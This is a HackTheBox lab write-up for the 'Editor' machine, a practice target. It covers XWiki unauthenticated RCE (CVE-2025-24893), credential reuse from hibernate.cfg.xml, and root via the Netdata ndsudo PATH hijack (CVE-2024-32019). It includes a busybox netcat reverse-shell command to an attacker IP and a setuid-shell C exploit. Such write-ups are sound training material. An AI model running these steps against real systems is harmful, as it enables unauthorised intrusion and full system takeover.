# <div align="center">[Editor - HackTheBox writeup](https://app.hackthebox.com/machines/Editor)</div>

<div align="center">Exploiting an XWiki unauthenticated RCE (CVE-2025-24893) for a foothold, reading database credentials from the XWiki config to move to a real user over SSH, and escalating to root through a vulnerable Netdata ndsudo plugin (CVE-2024-32019).</div>

<div align="center"> <img alt="Difficulty: Easy" src="https://img.shields.io/badge/Difficulty-Easy-brightgreen" /> <img alt="OS: Linux" src="https://img.shields.io/badge/OS-Linux-blue" /> </div>

<p align="center"><img src="images/01-banner.png" alt="Editor" width="300" /></p>

## Introduction

**Editor** is an Easy Linux machine. I gained initial access by exploiting **CVE-2025-24893** in **XWiki** to get a shell as the `xwiki` user. Further enumeration revealed a misconfigured **Netdata ndsudo plugin** vulnerable to **CVE-2024-32019**, which allowed me to escalate to root. This box shows how outdated software and misconfigurations can lead to full system compromise.

## Enumeration

I began by adding the target IP to my hosts file for easier access:

```
echo "10.10.11.80 editor.htb" | sudo tee -a /etc/hosts
```

Next, I ran an Nmap scan to identify open ports and services:

```
nmap -sV -sC -Pn 10.10.11.80
```

The scan results revealed:

- **22/tcp:** OpenSSH 8.9p1 (Ubuntu)
- **80/tcp:** nginx 1.18.0, redirects to `http://editor.htb/`
- **8080/tcp:** Jetty 10.0.20 hosting XWiki, with WebDAV enabled and several disallowed paths in `robots.txt`.

Visiting the XWiki instance on port 8080, I checked the version at the bottom of the page.

```
XWiki Version: 15.10.8
```

<p align="center"><img src="images/02-xwiki-version.png" alt="XWiki version 15.10.8" /></p>

This confirmed that **XWiki 15.10.8** was running on port 8080 and would be the initial target for exploitation.

## Vulnerability Identification

During enumeration, I found that **XWiki 15.10.8** is vulnerable to **CVE-2025-24893**, which affects versions earlier than 15.10.11. This vulnerability allows remote code execution with unauthenticated access. A public proof of concept is available here:

```
https://github.com/gunzf0x/CVE-2025-24893
```

## Exploitation (Reverse Shell)

To exploit the vulnerability and gain initial access, I cloned the PoC repository:

```
git clone https://github.com/gunzf0x/CVE-2025-24893
cd CVE-2025-24893
```

Next, I executed the exploit, targeting the XWiki instance and specifying my attacker machine for the reverse shell:

```
python3 CVE-2025-24893.py -t http://editor.htb:8080/ -c 'busybox nc 10.10.14.25 4444 -e /bin/bash'
```

On my local machine, I started a Netcat listener to catch the shell:

```
nc -lnvp 4444
```

The connection succeeded, and I obtained a shell as the `xwiki` user. To make it fully interactive, I upgraded it to a pseudo-terminal:

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

## Finding User Credentials (oliver)

While exploring the system, I noticed a home directory for another user:

```
cd /home
ls
# oliver
```

Entering the directory showed that access was denied:

```
cd oliver
# bash: cd: oliver: Permission denied
```

This prompted me to look for stored credentials. Inspecting the XWiki configuration files revealed a password in `hibernate.cfg.xml`:

```
cat /usr/lib/xwiki/WEB-INF/hibernate.cfg.xml | grep password
```

Among the entries, one stood out:

```
<property name="hibernate.connection.password">theEd1t0rTeam99</property>
```

This indicated that the password `theEd1t0rTeam99` could be reused to log in as the `oliver` user.

## User Flag

Using the discovered credentials, I was able to SSH into the machine as `oliver`:

```
ssh oliver@editor.htb
```

Once logged in, I read the user flag:

```
ls
# user.txt
cat user.txt
```

## Privilege Escalation

While enumerating for privilege escalation paths, I searched for SUID binaries:

```
find / -type f -perm -4000 -user root 2>/dev/null
```

This revealed a vulnerable Netdata plugin:

```
/opt/netdata/usr/libexec/netdata/plugins.d/ndsudo
```

It is susceptible to **CVE-2024-32019**, allowing arbitrary code execution as root.

## Exploitation (Root)

On my local machine, I created a simple C exploit:

```
nano exploit.c
```

Content of `exploit.c`:

```
#include <unistd.h>

int main() {
    setuid(0); setgid(0);
    execl("/bin/bash", "bash", NULL);
    return 0;
}
```

Compile it locally:

```
gcc exploit.c -o nvme
```

Transfer the binary to the target:

```
scp nvme oliver@editor.htb:/tmp
```

On the target, prepare and run the exploit:

```
cd /tmp
chmod +x nvme
export PATH=/tmp:$PATH
/opt/netdata/usr/libexec/netdata/plugins.d/ndsudo nvme-list
```

This executed the `nvme` binary with root privileges, giving a root shell.

## Root

After successfully exploiting the vulnerable Netdata ndsudo plugin, I gained a root shell:

```
whoami
# root
cat /root/root.txt
```

<p align="center"><img src="images/03-root-flag.png" alt="Root access and flag" /></p>

## Exploits Used

- [XWiki CVE-2025-24893 (unauthenticated RCE)](https://github.com/gunzf0x/CVE-2025-24893)
- [Netdata ndsudo CVE-2024-32019 (local privilege escalation)](https://github.com/AzureADTrent/CVE-2024-32019-POC)
